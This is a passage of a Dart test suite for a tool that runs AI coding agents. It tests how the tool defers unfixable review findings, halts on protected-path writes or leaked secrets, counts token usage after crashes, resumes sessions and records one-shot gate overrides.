      final brief = launches(runner, 'review/spec/S1-fix').single.prompt;
      expect(brief, contains('The gate allows removing exactly these tests'));
      for (final n in names) {
        expect(brief, contains(n));
      }
    });

    test('a finding without remove_tests gets no --allow-removed', () async {
      final gates = FakeGates();
      await run(runnerWith([found('naming')]), gates, FakeGitHub());
      expect(
        gates.calls.where((c) => c.startsWith('quick ')),
        everyElement(isNot(contains('--allow-removed'))),
      );
    });

    group('a finding that cannot be fixed by rung 2', () {
      test('is deferred: its work is discarded, the PR says so, the next '
          'finding is processed and the chain finishes', () async {
        final runner = runnerWith([found('hard one'), found('easy one')]);
        final gates = FakeGates()
          ..script['quick'] = [false, false, false, false];
        final gh = FakeGitHub();
        expect(await run(runner, gates, gh), 0);

        final hard = launches(runner, 'review/spec/S1-fix');
        expect(hard.map((s) => '${s.model} ${s.effort}'), [
          'sonnet low',
          'sonnet low',
          'sonnet medium',
          'sonnet medium',
        ]);
        expect(
          runner.calls.where((s) => s.role == 'diagnostician'),
          isEmpty,
          reason: 'a finding left to the reviewer is not worth an Opus run',
        );
        expect(launches(runner, 'review/spec/S2-fix'), hasLength(1));
        expect(await specReview(), [
          'review-defer S1',
          'review-fix S2',
          'review',
        ]);

        expect(await f.git(['status', '--porcelain']), isEmpty);
        final code = f.ws.read('packages/demo/lib/demo.dart');
        expect(code, isNot(contains('review/spec/S1-fix')));
        expect(code, contains('review/spec/S2-fix'));

        final reply = gh.replies.single;
        expect(reply.$1, 'S1');
        expect(reply.$2, contains('**Not fixed by the agent**'));
        expect(reply.$2, contains('Left for the reviewer.'));
        expect(reply.$2, contains('the gate still fails after the last rung'));

        final deferred = Ledger(paths.ledger('01'))
            .read()
            .where((r) => r['kind'] == 'deferred')
            .toList();
        expect(deferred, [allOf(containsPair('id', 'S1'), contains('reason'))]);

        final body = gh.prs['feat-topic--01']!.body;
        expect(body, contains('Deferred findings'));
        expect(body, contains('hard one'));
        expect(body, contains('packages/demo/lib/demo.dart'));
        expect(body, isNot(contains('easy one` | ')));
        expect(gh.events, contains('ready 1'));
        expect(
          gh.events,
          contains(allOf(contains('agent:ready'), contains('agent:deferred'))),
        );
      });

      test(
        'with nothing else to fix, runs no chain gate after the review',
        () async {
          final gates = FakeGates()
            ..script['quick'] = [false, false, false, false];
          expect(
            await run(runnerWith([found('hard one')]), gates, FakeGitHub()),
            0,
          );
          expect(
            gates.calls.where((c) => c.startsWith('chain-gate ')),
            hasLength(1),
          );
        },
      );

      test('is not attempted again by a re-run', () async {
        var halt = true;
        final runner = runnerWith(
          [found('hard one'), found('easy one')],
          other: (spec) {
            if (spec.env['AGENT_KEY'] == 'review/spec/S2-fix' && halt) {
              f.write('docs/oops.md', 'x\n');
            }
            return null;
          },
        );
        final gates = FakeGates()
          ..script['quick'] = [false, false, false, false];
        expect(await run(runner, gates, FakeGitHub()), 1);
        expect((await specReview()), ['review-defer S1']);

        halt = false;
        f.delete('docs/oops.md');
        await f.git(['checkout', '--', '.']);
        runner.calls.clear();
        expect(await run(runner, gates, FakeGitHub(), retry: true), 0);
        expect(launches(runner, 'review/spec/S1-fix'), isEmpty);
        expect(launches(runner, 'review/spec/S2-fix'), hasLength(1));
        expect(await specReview(), [
          'review-defer S1',
          'review-fix S2',
          'review',
        ]);
      });

      test('two agents disputing the gate in a row defer it too', () async {
        final runner = runnerWith(
          [found('contested')],
          other: (spec) => spec.role == 'fixer'
              ? result(spec, {
                  'status': 'test_dispute',
                  'summary': 'the gate is wrong',
                  'notes': 'n',
                })
              : null,
        );
        final gates = FakeGates()..script['quick'] = [false, false];
        final gh = FakeGitHub();
        expect(await run(runner, gates, gh), 0);
        expect(launches(runner, 'review/spec/S1-fix'), hasLength(2));
        expect(await specReview(), ['review-defer S1', 'review']);
        expect(gh.replies.single.$2, contains('dispute the gate'));
      });

      test('a reply that cannot be sent does not fail the chain', () async {
        final gates = FakeGates()
          ..script['quick'] = [false, false, false, false];
        final gh = FakeGitHub()..failures['replyToFinding'] = 1000;
        expect(await run(runnerWith([found('hard one')]), gates, gh), 0);
        expect(await specReview(), ['review-defer S1', 'review']);
        expect(gh.prs['feat-topic--01']!.body, contains('Deferred findings'));
      });
    });

    group('halts that are not deferred', () {
      test('a protected path written by a fixer still halts', () async {
        final runner = runnerWith(
          [found('naming')],
          other: (spec) {
            if (spec.role == 'fixer') f.write('docs/oops.md', 'x\n');
            return null;
          },
        );
        final gh = FakeGitHub();
        final log = <String>[];
        expect(await run(runner, FakeGates(), gh, log: log), 1);
        expect(log.join('\n'), contains('a protected path was modified'));
        expect(await specReview(), isNot(contains('review-defer S1')));
        expect(gh.replies, isEmpty);
        expect(
          File('${f.dir.path}/docs/oops.md').existsSync(),
          isTrue,
          reason: 'never discarded: a human must see it',
        );
      });

      test('a secret in a fixer\'s change still halts', () async {
        f.write('packages/core/env/.env.dev', 'POSTHOG_API_KEY=$secret\n');
        final runner = runnerWith(
          [found('naming')],
          other: (spec) {
            if (spec.role == 'fixer') {
              f.write('packages/demo/lib/leak.dart', "const k = '$secret';\n");
            }
            return null;
          },
        );
        final gh = FakeGitHub();
        expect(await run(runner, FakeGates(), gh), 1);
        expect(await specReview(), isNot(contains('review-defer S1')));
        expect(await specReview(), isNot(contains('review-fix S1')));
        expect(gh.replies, isEmpty);
        expect(f.ws.exists('packages/demo/lib/leak.dart'), isTrue);
      });

      test(
        'an infrastructure failure while a fixer works still halts',
        () async {
          final gh = FakeGitHub();
          final gates = FakeGates();
          final runner = runnerWith(
            [found('naming')],
            other: (spec) {
              if (spec.role == 'fixer') throw StateError('orchestrator bug');
              return null;
            },
          );
          expect(await run(runner, gates, gh), 3);
          expect(await specReview(), isNot(contains('review-defer S1')));
        },
      );
    });
  });

  group('the posted review checks itself', () {
    FakeRunner oneFinding() {
      var reviewed = false;
      return FakeRunner((spec) {
        if (spec.role == 'spec-reviewer' && !reviewed) {
          reviewed = true;
          return result(spec, {
            'findings': [
              {
                'title': 'off by one',
                'file': 'packages/demo/lib/demo.dart',
                'line': 1,
                'category': 'correctness',
                'package': 'packages/demo',
                'body': 'b',
                'spec_ref': 'A1',
              },
            ],
          });
        }
        if (spec.role == 'skeptic') {
          return verdicts(spec);
        }
        return defaultAgent(f, spec);
      });
    }

    Future<int> run(FakeGitHub gh) => chainRun(
      f,
      paths,
      runner: oneFinding(),
      gates: FakeGates(),
      gh: gh,
    ).run();

    List<String> reviews(FakeGitHub gh) => [
      for (final e in gh.events)
        if (e.startsWith('review ')) e,
    ];

    test('a finding that shows inline is posted once', () async {
      final gh = FakeGitHub();
      expect(await run(gh), 0);
      expect(reviews(gh), ['review 1', 'review 0']);
    });

    test('a finding GitHub lost is posted again', () async {
      final gh = FakeGitHub()..dropInlineComments = 1;
      expect(await run(gh), 0);
      expect(reviews(gh), ['review 1', 'review 1', 'review 0']);
      expect(gh.inlineComments.where((c) => c.contains('S1 · ')), hasLength(1));
    });

    test('a finding lost twice goes into a review body', () async {
      final gh = FakeGitHub()..dropInlineComments = 2;
      expect(await run(gh), 0);
      expect(reviews(gh), ['review 1', 'review 1', 'review 0', 'review 0']);
      expect(
        gh.posted.where((t) => t.contains('off by one')).join('\n'),
        contains('packages/demo/lib/demo.dart:1'),
      );
    });

    test('a review that cannot be read back is not posted again', () async {
      final gh = FakeGitHub()..failures['reviewComments'] = 1000;
      expect(await run(gh), 0);
      expect(reviews(gh), ['review 1', 'review 0']);
    });

    test('a review with no findings is not read back', () async {
      final gh = FakeGitHub()..failures['reviewComments'] = 1000;
      await chainRun(
        f,
        paths,
        runner: FakeRunner((spec) => defaultAgent(f, spec)),
        gates: FakeGates(),
        gh: gh,
      ).run();
      expect(gh.displayed.where((m) => m == 'reviewComments'), isEmpty);
    });
  });

  group('state files that survive a crash', () {
    const stream =
        '{"type":"assistant","message":{"id":"m1","usage":{"input_tokens":100,'
        '"output_tokens":40,"cache_read_input_tokens":60},"content":[]}}\n'
        '{"type":"assistant","message":{"id":"m2","usage":{"input_tokens":10,'
        '"output_tokens":20},"content":[]}}\n';

    Map<String, Object?> launch(
      String session, {
      String key = '01-01/red',
      String? id,
    }) => {
      'kind': 'launch',
      'key': key,
      'role': 'test-writer',
      'rung': 1,
      'attempt': 1,
      'model': 'sonnet',
      'effort': 'low',
      'session': session,
      'launch': id ?? 'l-$session',
    };

    void transcript(String session, String text) => File(paths.log(session))
      ..parent.createSync(recursive: true)
      ..writeAsStringSync(text);

    ChainRun plain({Budgets budgets = const Budgets(), AgentRunner? runner}) =>
        chainRun(
          f,
          paths,
          runner: runner ?? FakeRunner((spec) => defaultAgent(f, spec)),
          gates: FakeGates(),
          gh: FakeGitHub(),
          budgets: budgets,
        );

    test('a corrupt review state makes the run redo that review', () async {
      final file = File(paths.review('01', 'spec'))
        ..parent.createSync(recursive: true)
        ..writeAsStringSync('{"findings": [{"id"');
      expect(await plain().run(), 0);
      expect(
        file.parent.listSync().map((e) => p.basename(e.path)),
        contains(startsWith('chain-01-spec.json.corrupt-')),
      );
      expect(File(paths.review('01', 'spec')).existsSync(), isTrue);
    });

    test('a corrupt disputes file is read as none', () async {
      File(paths.disputes)
        ..parent.createSync(recursive: true)
        ..writeAsStringSync('{"01": ');
      expect(await plain().run(), 0);
    });

    test('a damaged bench file is read as none', () async {
      File(paths.bench('01'))
        ..parent.createSync(recursive: true)
        ..writeAsStringSync('{"x"');
      expect(await plain().run(), 0);
    });

    test('a damaged ledger line does not stop the run', () async {
      File(paths.ledger('01'))
        ..parent.createSync(recursive: true)
        ..writeAsStringSync('{"kind":"agent","key":"01-01/');
      expect(await plain().run(), 0);
    });

    test('every launch is in the ledger before the agent runs', () async {
      final seen = <bool>[];
      final runner = FakeRunner((spec) {
        seen.add(
          Ledger(paths.ledger('01')).read().any(
            (r) =>
                r['kind'] == 'launch' &&
                r['session'] == spec.sessionId &&
                r['key'] == spec.env['AGENT_KEY'] &&
                r['role'] == spec.role,
          ),
        );
        return defaultAgent(f, spec);
      });
      expect(await plain(runner: runner).run(), 0);
      expect(seen, isNotEmpty);
      expect(seen, everyElement(isTrue));
      final records = Ledger(paths.ledger('01')).read();
      final launches = [
        for (final r in records)
          if (r['kind'] == 'launch') r['launch'],
      ];
      expect(launches.toSet(), hasLength(launches.length));
      expect(
        [
          for (final r in records)
            if (r['kind'] == 'agent') r['launch'],
        ],
        launches,
        reason: 'each agent record names its launch',
      );
    });

    test('a launch with a transcript and no agent record is counted', () {
      final run = plain();
      run.ledger.record(LedgerRow.fromJson(launch('s1')));
      transcript('s1', stream);
      run.reconcileLedger();
      final runs = run.ledger.agentRows.toList();
      expect(runs, hasLength(1));
      expect(runs.single.subtype, 'interrupted');
      expect(runs.single.key, '01-01/red');
      expect(runs.single.role, 'test-writer');
      expect(runs.single.rung, 1);
      expect(runs.single.session, 's1');
      expect(run.ledger.usage.total, 230);
    });

    test('reconciling twice counts a launch once', () {
      final run = plain();
      run.ledger.record(LedgerRow.fromJson(launch('s1')));
      transcript('s1', stream);
      run
        ..reconcileLedger()
        ..reconcileLedger();
      expect(run.ledger.agentRows, hasLength(1));
    });

    test('a launch with an agent record, or no transcript, is left alone', () {
      final run = plain();
      run.ledger
        ..record(LedgerRow.fromJson(launch('s1')))
        ..record(
          LedgerRow.fromJson({
            'kind': 'agent',
            'key': '01-01/red',
            'session': 's1',
            'launch': 'l-s1',
            'usage': const Usage(input: 5).toJson(),
          }),
        )
        ..record(LedgerRow.fromJson(launch('s2')));
      transcript('s1', stream);
      run.reconcileLedger();
      expect(run.ledger.agentRows, hasLength(1));
      expect(run.ledger.usage.total, 5);
    });

    test('a resumed session is charged only what earlier launches did not', () {
      final run = plain();
      run.ledger
        ..record(LedgerRow.fromJson(launch('s1', id: 'first')))
        ..record(
          LedgerRow.fromJson({
            'kind': 'agent',
            'key': '01-01/red',
            'session': 's1',
            'launch': 'first',
            'usage': const Usage(
              input: 100,
              output: 40,
              cacheRead: 60,
            ).toJson(),
          }),
        )
        ..record(LedgerRow.fromJson(launch('s1', id: 'second')));
      transcript('s1', stream);
      run.reconcileLedger();
      final interrupted = run.ledger.agentRows.last;
      expect(interrupted.subtype, 'interrupted');
      expect(interrupted.usage.total, 30);
    });

    test('the interrupted tokens count against the phase budget', () async {
      final run = plain(budgets: const Budgets(phaseTokens: 200));
      run.ledger.record(LedgerRow.fromJson(launch('s1')));
      transcript('s1', stream);
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      final code = await plain(
        budgets: const Budgets(phaseTokens: 200),
        runner: runner,
      ).run();
      expect(code, 1);
      expect(runner.calls, isEmpty, reason: 'the phase had spent its budget');
      expect(Ledger(paths.ledger('01')).usage.total, 230);
    });

    test('an interrupted run is not an overrun', () async {
      final run = plain(budgets: const Budgets(overruns: 1));
      run.ledger.record(LedgerRow.fromJson(launch('s1')));
      transcript('s1', stream);
      expect(
        await plain(budgets: const Budgets(overruns: 1)).run(),
        0,
        reason: 'only budget_exceeded runs count toward step too big',
      );
    });

    test('a killed agent is counted by the next run', () async {
      var killed = false;
      final runner = FakeRunner((spec) {
        if (spec.role == 'test-writer' && !killed) {
          killed = true;
          transcript(spec.sessionId, stream);
          throw const ProcessException('claude', [], 'killed');
        }
        return defaultAgent(f, spec);
      });
      expect(await plain(runner: runner).run(), 3);
      expect(Ledger(paths.ledger('01')).agentRows, isEmpty);
      expect(await plain(runner: runner).run(), 0);
      final interrupted = Ledger(paths.ledger('01')).agentRows
          .where((r) => r.subtype == 'interrupted');
      expect(interrupted, hasLength(1));
    });
  });

  group('halt memory', () {
    FakeGates failingRed() =>
        FakeGates()..script['red'] = List.filled(15, false, growable: true);

    Future<int> halted({FakeGates? gates, FakeRunner? runner}) => chainRun(
      f,
      paths,
      runner: runner ?? FakeRunner((spec) => defaultAgent(f, spec)),
      gates: gates ?? failingRed(),
      gh: FakeGitHub(),
    ).run();

    Map<String, Object?> haltFile() =>
        jsonDecode(File(paths.halt('01')).readAsStringSync())
            as Map<String, Object?>;

    Future<void> humanFix() async {
      await f.git(['add', '-A']);
      await f.git([
        'commit',
        '-q',
        '-m',
        'fix by hand\n\nAgent-Topic: topic\nAgent-Chain: 01\nAgent-Step: 01-01\nAgent-Phase: human',
      ]);
    }

    test('a halt is remembered with what it was about', () async {
      expect(await halted(), 1);
      final h = haltFile();
      expect(h['key'], '01-01/red');
      expect(h['where'], '01-01/red');
      expect(h['reason'], contains('after the last rung (rung 5)'));
      expect(h['exhausted'], isTrue);
      expect(h['head'], await f.git(['rev-parse', 'HEAD']));
      expect(h['report'], contains('Chain run halted'));
      expect(
        h['plan'],
        sha256OfText(f.ws.read('docs/specs/topic/chains/01-first/01-01-a.md')),
        reason: 'a step halt is pinned to its step file',
      );
      expect(h['tree'], matches(RegExp(r'^[0-9a-f]{64}$')));
    });

    test('a halt that is not a spent ladder is not exhausted', () async {
      final code = await chainRun(
        f,
        paths,
        runner: FakeRunner((spec) => defaultAgent(f, spec)),
        gates: FakeGates()..script['red'] = [false],
        gh: FakeGitHub(),
        budgets: const Budgets(phaseTokens: 100),
      ).run();
      expect(code, 1, reason: 'the second launch finds the budget spent');
      expect(haltFile()['reason'], contains('step too big'));
      expect(haltFile()['exhausted'], isFalse);
    });

    test('a re-run with nothing changed stops at once, for free', () async {
      expect(await halted(), 1);
      final head = await f.git(['rev-parse', 'HEAD']);
      final status = await f.git(['status', '--porcelain']);
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      final gates = FakeGates();
      final gh = FakeGitHub();
      final log = <String>[];
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: gh,
        log: log,
      ).run();
      expect(code, 1);
      expect(runner.calls, isEmpty);
      expect(gates.calls, isEmpty);
      expect(gh.calls, isEmpty);
      expect(gh.events, isEmpty);
      expect(
        log.join('\n'),
        allOf(
          contains('Chain run halted'),
          contains('nothing changed since this halt'),
          contains('RETRY=1'),
        ),
      );
      expect(await f.git(['rev-parse', 'HEAD']), head);
      expect(await f.git(['status', '--porcelain']), status);
      expect(File(paths.halt('01')).existsSync(), isTrue, reason: 'kept');
    });

    test('a commit after the halt clears it and the gate runs', () async {
      expect(await halted(), 1);
      await humanFix();
      final gates = FakeGates();
      expect(await halted(gates: gates), 0);
      expect(gates.calls.first, 'red topic 01-01');
      expect(File(paths.halt('01')).existsSync(), isFalse);
    });

    test('an edit to a file the halt left dirty is a change', () async {
      expect(await halted(), 1);
      final dirty = (await f.git(['status', '--porcelain', '-uall']))
          .split('\n')
          .map((l) => l.substring(3))
          .first;
      f.write(dirty, '${f.ws.read(dirty)}// edited by a human\n');
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      final log = <String>[];
      await expectLater(
        chainRun(
          f,
          paths,
          runner: runner,
          gates: FakeGates(),
          gh: FakeGitHub(),
          log: log,
        ).run(),
        throwsA(isA<GateError>()),
        reason: 'past the halt memory, a dirty tree needs a commit',
      );
      expect(log.join('\n'), isNot(contains('nothing changed')));
      expect(File(paths.halt('01')).existsSync(), isTrue);
    });

    test('RETRY=1 runs again, and clears the halt', () async {
      expect(await halted(), 1);
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      final gates = FakeGates();
      expect(
        await chainRun(
          f,
          paths,
          runner: runner,
          gates: gates,
          gh: FakeGitHub(),
          retry: true,
        ).run(),
        0,
      );
      expect(File(paths.halt('01')).existsSync(), isFalse);
    });

    test(
      'RETRY=1 after a spent ladder launches once, at the last rung',
      () async {
        expect(await halted(), 1);
        final runner = FakeRunner((spec) => defaultAgent(f, spec));
        final gates = FakeGates()..script['red'] = [false];
        expect(
          await chainRun(
            f,
            paths,
            runner: runner,
            gates: gates,
            gh: FakeGitHub(),
            retry: true,
          ).run(),
          0,
        );
        final red = runner.calls.where(
          (s) => s.env['AGENT_KEY'] == '01-01/red',
        );
        expect(red, hasLength(1));
        expect(red.single.model, ladder.last.model);
        expect(red.single.effort, ladder.last.effort);
        expect(
          runner.calls.where((s) => s.role == 'diagnostician'),
          isEmpty,
          reason: 'the diagnosis of the first climb is not paid for again',
        );
        expect(
          red.single.prompt,
          contains('Work so far'),
          reason: 'the failed attempts left their work in the tree',
        );
        expect(gates.calls.take(2), ['red topic 01-01', 'red topic 01-01']);
      },
    );

    test(
      'RETRY=1 after a spent ladder runs no agent when the gate passes now',
      () async {
        expect(await halted(), 1);
        final runner = FakeRunner((spec) => defaultAgent(f, spec));
        expect(
          await chainRun(
            f,
            paths,
            runner: runner,
            gates: FakeGates(),
            gh: FakeGitHub(),
            retry: true,
          ).run(),
          0,
        );
        expect(
          runner.calls.where((s) => s.env['AGENT_KEY'] == '01-01/red'),
          isEmpty,
        );
      },
    );

    test('RETRY=1 over a commit starts the ladder from rung 1', () async {
      expect(await halted(), 1);
      await humanFix();
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      final gates = FakeGates()..script['red'] = [false, false];
      expect(
        await chainRun(
          f,
          paths,
          runner: runner,
          gates: gates,
          gh: FakeGitHub(),
          retry: true,
        ).run(),
        0,
      );
      final red = runner.calls.where((s) => s.env['AGENT_KEY'] == '01-01/red');
      expect(red.first.model, ladder.first.model);
    });

    test('the unit is retried once: a second halt is a new ladder', () async {
      expect(await halted(), 1);
      final gates = failingRed();
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      expect(
        await chainRun(
          f,
          paths,
          runner: runner,
          gates: gates,
          gh: FakeGitHub(),
          retry: true,
        ).run(),
        1,
      );
      expect(
        runner.calls.where((s) => s.env['AGENT_KEY'] == '01-01/red'),
        hasLength(1),
        reason: 'one last-rung launch',
      );
      expect(haltFile()['exhausted'], isTrue);
    });

    test('an infrastructure halt is not remembered', () async {
      final runner = FakeRunner((spec) {
        if (spec.role == 'test-writer') {
          throw const ProcessException('claude', [], 'killed');
        }
        return defaultAgent(f, spec);
      });
      expect(await halted(gates: FakeGates(), runner: runner), 3);
      expect(File(paths.halt('01')).existsSync(), isFalse);
    });

    test('a damaged halt file is set aside and the run goes on', () async {
      File(paths.halt('01'))
        ..parent.createSync(recursive: true)
        ..writeAsStringSync('{"key": "01-01/red", "he');
      expect(await halted(gates: FakeGates()), 0);
      expect(
        Directory(paths.dir).listSync().map((e) => p.basename(e.path)),
        contains(startsWith('halt-01.json.corrupt-')),
      );
    });

    test('a halt of another chain is left alone', () async {
      File(paths.halt('02'))
        ..parent.createSync(recursive: true)
        ..writeAsStringSync('{}');
      expect(await halted(gates: FakeGates()), 0);
      expect(File(paths.halt('02')).existsSync(), isTrue);
    });
  });

  group('resuming only while the cache is warm', () {
    final t0 = DateTime.utc(2026, 10, 4, 12);

    void age(Duration d) {
      final j = jsonDecode(
        File(paths.inProgress).readAsStringSync(),
      ) as Map<String, Object?>;
      j['savedAt'] = t0.subtract(d).toIso8601String();
      File(paths.inProgress).writeAsStringSync(jsonEncode(j));
    }

    Future<InProgress> crashAt(FakeRunner runner) async {
      expect(
        await chainRun(
          f,
          paths,
          runner: runner,
          gates: FakeGates(),
          gh: FakeGitHub(),
          now: () => t0,
        ).run(),
        3,
      );
      return InProgress.load(paths.inProgress)!;
    }

    FakeRunner crashing(String role, {required void Function() onCrash}) {
      var crashed = false;
      return FakeRunner((spec) {
        if (spec.role == role && !crashed) {
          crashed = true;
          onCrash();
          throw const ProcessException('claude', [], 'killed');
        }
        return defaultAgent(f, spec);
      });
    }

    test('the record carries when it was saved', () async {
      final record = await crashAt(crashing('implementer', onCrash: () {}));
      expect(record.savedAt, t0);
    });

    test('a record 2 minutes old resumes its session', () async {
      final runner = crashing('implementer', onCrash: () {});
      final record = await crashAt(runner);
      age(const Duration(minutes: 2));
      expect(
        await chainRun(
          f,
          paths,
          runner: runner,
          gates: FakeGates(),
          gh: FakeGitHub(),
          now: () => t0,
        ).run(),
        0,
      );
      final next = runner.calls
          .where((s) => s.role == 'implementer')
          .toList()[1];
      expect(next.resume, isTrue);
      expect(next.sessionId, record.session);
    });

    test(
      'a record 20 minutes old starts a new session at the same rung',
      () async {
        final runner = crashing(
          'implementer',
          onCrash: () => f.write(
            'packages/demo/lib/demo.dart',
            'int answer() => 42; // half done\n',
          ),
        );
        final record = await crashAt(runner);
        age(const Duration(minutes: 20));
        expect(
          await chainRun(
            f,
            paths,
            runner: runner,
            gates: FakeGates(),
            gh: FakeGitHub(),
            now: () => t0,
          ).run(),
          0,
        );
        final next = runner.calls
            .where((s) => s.role == 'implementer')
            .toList()[1];
        expect(next.resume, isFalse);
        expect(next.sessionId, isNot(record.session));
        expect(next.model, ladder[record.rung - 1].model);
        expect(next.prompt, contains('earlier session'));
        expect(next.prompt, contains('Work so far'));
        expect(next.prompt, contains('half done'));
        final attempts = [
          for (final r in Ledger(paths.ledger('01')).agentRows)
            if (r.session == next.sessionId) r.attempt,
        ];
        expect(attempts, [record.attempt], reason: 'the attempt is not spent');
      },
    );

    test('a record from before savedAt existed is not resumed', () async {
      final runner = crashing('implementer', onCrash: () {});
      final record = await crashAt(runner);
      final j = jsonDecode(
        File(paths.inProgress).readAsStringSync(),
      ) as Map<String, Object?>;
      File(paths.inProgress)
          .writeAsStringSync(jsonEncode(j..remove('savedAt')));
      await chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates(),
        gh: FakeGitHub(),
        now: () => t0,
      ).run();
      final next = runner.calls
          .where((s) => s.role == 'implementer')
          .toList()[1];
      expect(next.resume, isFalse);
      expect(next.sessionId, isNot(record.session));
    });

    test('a fixed-model role is resumed or restarted the same way', () async {
      final runner = crashing('spec-reviewer', onCrash: () {});
      final record = await crashAt(runner);
      age(const Duration(minutes: 20));
      await chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates(),
        gh: FakeGitHub(),
        now: () => t0,
      ).run();
      final next = runner.calls
          .where((s) => s.role == 'spec-reviewer')
          .toList()[1];
      expect(next.resume, isFalse);
      expect(next.sessionId, isNot(record.session));
      expect(next.prompt, contains('earlier session'));
      expect(next.prompt, contains('return your structured result'));
    });

    test('the window is configurable', () async {
      final runner = crashing('implementer', onCrash: () {});
      final record = await crashAt(runner);
      age(const Duration(minutes: 20));
      await chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates(),
        gh: FakeGitHub(),
        now: () => t0,
        budgets: const Budgets(resumeWithinMinutes: 30),
      ).run();
      final next = runner.calls
          .where((s) => s.role == 'implementer')
          .toList()[1];
      expect(next.resume, isTrue);
      expect(next.sessionId, record.session);
    });
  });
  group('what a halt report carries', () {
    Map<String, Object?> haltFile() =>
        jsonDecode(File(paths.halt('01')).readAsStringSync())
            as Map<String, Object?>;

    test('a spent ladder reports what the last agent said', () async {
      final runner = FakeRunner((spec) {
        defaultAgent(f, spec);
        return result(spec, {
          'status': 'done',
          'summary': 'the red gate rejects a correct test',
          'notes': 'the scanner misreads the typed fuzzProperty',
        });
      });
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates()
          ..script['red'] = List.filled(15, false, growable: true),
        gh: FakeGitHub(),
      ).run();
      expect(code, 1);
      expect(
        haltFile()['report'],
        allOf(
          contains('What the last agent reported'),
          contains('the red gate rejects a correct test'),
          contains('the scanner misreads the typed fuzzProperty'),
        ),
      );
    });

    test('two disputing agents in a row are quoted in the halt', () async {
      final runner = FakeRunner(
        (spec) => spec.role == 'fixer'
            ? result(spec, {
                'status': 'test_dispute',
                'summary': 'the gate misreads the test',
                'notes': 'scanner cannot see a typed fuzzProperty',
              })
            : defaultAgent(f, spec),
      );
      final code = await chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates()
          ..script['check'] = List.filled(10, false, growable: true),
        gh: FakeGitHub(),
      ).run();
      expect(code, 1);
      expect(
        haltFile()['report'],
        allOf(
          contains('two agents in a row dispute'),
          contains('What the last agent reported'),
          contains('scanner cannot see a typed fuzzProperty'),
        ),
      );
    });
  });

  group('a one-shot gate override', () {
    const reason = 'the gate misreads a correct fixture';

    FakeGates failing(String gate, [int times = 30]) =>
        FakeGates()..script[gate] = List.filled(times, false, growable: true);

    Future<int> halt(FakeGates gates, {FakeRunner? runner}) => chainRun(
      f,
      paths,
      runner: runner ?? FakeRunner((spec) => defaultAgent(f, spec)),
      gates: gates,
      gh: FakeGitHub(),
    ).run();

    ChainRun overriding(
      String key, {
      FakeGates? gates,
      FakeRunner? runner,
      FakeGitHub? gh,
      String why = reason,
    }) => chainRun(
      f,
      paths,
      runner: runner ?? FakeRunner((spec) => defaultAgent(f, spec)),
      gates: gates ?? FakeGates(),
      gh: gh ?? FakeGitHub(),
      gateOverride: GateOverride(key, why),
    );

    Matcher gateError(Pattern text) => throwsA(
      isA<GateError>().having((e) => e.message, 'message', contains(text)),
    );

    test('skips the halted unit\'s gate once and records it', () async {
      expect(await halt(failing('red')), 1);
      final gates = FakeGates()..script['green'] = [false, true];
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      final gh = FakeGitHub();
      expect(
        await overriding(
          '01-01/red',
          gates: gates,
          runner: runner,
          gh: gh,
        ).run(),
        0,
      );
      expect(gates.calls, isNot(contains('red topic 01-01')));
      expect(gates.calls.first, 'green topic 01-01');
      expect(
        runner.calls.where((s) => s.env['AGENT_KEY'] == '01-01/red'),
        isEmpty,
        reason: 'the gate is replaced, not an agent attempt',
      );
      expect(
        runner.calls.where((s) => s.env['AGENT_KEY'] == '01-01/green'),
        hasLength(2),
        reason: 'the next unit\'s gate runs normally and fails once',
      );
      final commits = await chainCommits(f);
      expect(
        {
          for (final c in commits)
            if (c.trailers.containsKey('Override'))
              '${c.step}/${c.phase}': c.trailers['Override'],
        },
        {'01-01/red': reason},
      );
      final records = Ledger(paths.ledger('01')).read();
      expect(records.where((r) => r['kind'] == 'override'), [
        allOf(containsPair('key', '01-01/red'), containsPair('reason', reason)),
      ]);
      expect(
        gh.events.where((e) => e.contains('agent:overridden')),
        isNotEmpty,
      );
      expect(
        gh.posted.last,
        allOf(
          contains('## Overrides'),
          contains('01-01/red'),
          contains(reason),
        ),
      );
      expect(File(paths.halt('01')).existsSync(), isFalse);
    });

    test('a check halt is overridden at the check', () async {
      expect(await halt(failing('check')), 1);
      final gates = FakeGates();
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      expect(
        await overriding('01-01/check', gates: gates, runner: runner).run(),
        0,
      );
      expect(gates.calls, isNot(contains('check topic 01-01')));
      expect(runner.calls.where((s) => s.role == 'fixer'), isEmpty);
      final done = (await chainCommits(f))
          .firstWhere((c) => c.step == '01-01' && c.phase == 'done');
      expect(done.trailers['Override'], reason);
    });

    test('is an error without a halt for that unit', () async {
      await expectLater(overriding('01-01/red').run(), gateError('no halt'));
      expect(await halt(failing('red')), 1);
      await expectLater(
        overriding('01-02/red').run(),
        gateError('01-01/red'),
        reason: 'the halt is about another unit',
      );
    });

    test('is an error without a reason', () async {
      expect(await halt(failing('red')), 1);
      await expectLater(
        overriding('01-01/red', why: '  ').run(),
        gateError('reason'),
      );
    });

    test('is never allowed for the chain gate or a snap', () async {
      expect(await halt(failing('red')), 1);
      for (final key in ['chain-gate', '01-01/snap']) {
        await expectLater(overriding(key).run(), gateError(key));
      }
    });

    test('is not allowed over a halt that no gate verdict caused', () async {
      f.write(
        'packages/core/env/.env.dev',
        'POSTHOG_API_KEY=phc_FAKE0000apikey00000\n',
      );
      final leaking = FakeRunner((spec) {
        final r = defaultAgent(f, spec);
        if (spec.role == 'test-writer') {
          f.write(
            'packages/demo/test/leak_test.dart',
            "const k = 'phc_FAKE0000apikey00000';\n",
          );
        }
        return r;
      });
      expect(await halt(FakeGates(), runner: leaking), 1);
      await expectLater(
        overriding('01-01/red').run(),
        gateError('gate verdict'),
      );
    });

    test('is not allowed over a scope halt', () async {
      final gates = FakeGates()
        ..script['check'] = [false]
        ..failure['check'] = {
          'missing_cases': <String>[],
